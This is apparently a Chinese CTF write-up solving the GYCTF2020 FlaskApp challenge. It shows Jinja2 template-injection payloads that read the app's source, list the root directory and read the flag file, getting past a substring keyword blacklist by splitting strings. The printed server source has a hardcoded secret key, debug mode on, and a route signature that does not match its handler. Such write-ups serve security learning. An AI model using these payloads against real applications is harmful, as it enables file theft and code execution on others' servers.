---
title: "[GYCTF2020]FlaskApp"
category: "笔记"
date: "2024-05-30T03:47:00+08:00"
slug: "buu-gyctf2020-flaskapp"
excerpt: "考点：非预期，ssti模板注入。打开后我们可以看到提示里面说了失败乃成功之母，那么她既然是加解密的一个程序，加密就不用说了一般不会出错的，呢如果我们传入的解密是非base那么会发生什么 可以看…"
tags: ["CTF","BUUCTF","Web"]
image: "/assets/template/hero-friends-fons-2026.webp"
cardPosition: "50% 50%"
---

## 考点：非预期，ssti模板注入

![](/assets/legacy/a3542dd3ea67.webp)

打开后我们可以看到提示里面说了失败乃成功之母，那么她既然是加解密的一个程序，加密就不用说了一般不会出错的，呢如果我们传入的解密是非base那么会发生什么

![](/assets/legacy/fef20b86ffb2.webp)

可以看到题目开了debug同时我们可以从中看到题目使用的是flask模板jinja2存在ssti模板注入，那么我们直接注入获取他的源码（注入是先加密后解密）

```
{% for c in [].__class__.__base__.__subclasses__() %}{% if c.__name__=='catch_warnings' %}{{ c.__init__.__globals__['__builtins__'].open('app.py','r').read()}}{% endif %}{% endfor %}
```

```python
from flask import Flask, render_template, request, flash, redirect, url_for
from flask_wtf import FlaskForm
from wtforms import StringField, SubmitField
from wtforms.validators import DataRequired
from flask_bootstrap import Bootstrap
import base64

app = Flask(__name__)
app.config['SECRET_KEY'] = 's_e_c_r_e_t_k_e_y'
Bootstrap(app)

class Base64Form(FlaskForm):
    text = StringField('输入文本', validators=[DataRequired()])
    submit = SubmitField('提交')

@app.route('/hint', methods=['GET'])
def hint():
    message = "失败乃成功之母！！"
    return render_template("hint.html", txt=message)

@app.route('/', methods=['POST', 'GET'])
def base64_process(operation):
    form_class = Base64Form
    template_img = "flask.png"
    if operation == 'decode':
        form_class = Base64Form  # In this case, it's the same, but you could differentiate forms if needed.
        template_img = "flask1.png"

    form = form_class()
    if form.validate_on_submit():
        text = form.text.data
        if operation == 'encode':
            result = base64.b64encode(text.encode()).decode()
        else:  # Assuming 'decode' operation
            result = base64.b64decode(text.encode()).decode()
            if waf(result):
                flash("输入包含禁止的关键词！")
                return redirect(url_for(operation))

        flash(f"结果：{result}")
        return redirect(url_for(operation))

    return render_template("index.html", form=form, method=operation.capitalize(), img=template_img)

def waf(input_str):
    black_list = [
        "flag", "os", "system", "popen", "import", "eval", "chr",
        "request", "subprocess", "commands", "socket", "hex",
        "base64", "*", "?"
    ]
    if any(keyword in input_str.lower() for keyword in black_list):
        return True
    return False

@app.route('/<name>', methods=['GET'])
def not_found(name):
    return render_template("404.html", name=name)

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000, debug=True)
```

可以看到源码中有黑名单,但是他只是一个字符匹配不是正则匹配所以我们绕过的方法有很多，最简单的是我们直接给他进行字符拼接就好了

```
 black_list = [
        "flag", "os", "system", "popen", "import", "eval", "chr",
        "request", "subprocess", "commands", "socket", "hex",
        "base64", "*", "?"
    ]
```

接下来我们尝试读取他的目录

```
{% for c in [].__class__.__base__.__subclasses__() %}{% if c.__name__=='catch_warnings' %}{{ c.__init__.__globals__['__builtins__']['__im'+'port__']('o'+'s').listdir('/')}}{% endif %}{% endfor %}
```

![](/assets/legacy/5046a05ea4fd.webp)

可以看到我们flag就在根目录下，同时知道了文件名，接着我们直接读取就好了。

```
{% for c in [].__class__.__base__.__subclasses__() %}{% if c.__name__=='catch_warnings' %}{{ c.__init__.__globals__['__builtins__'].open('/this_is_the_fl'+'ag.txt','r').read()}}{% endif %}{% endfor %}
```

可以得到flag

![](/assets/legacy/3de3883dbee3.webp)
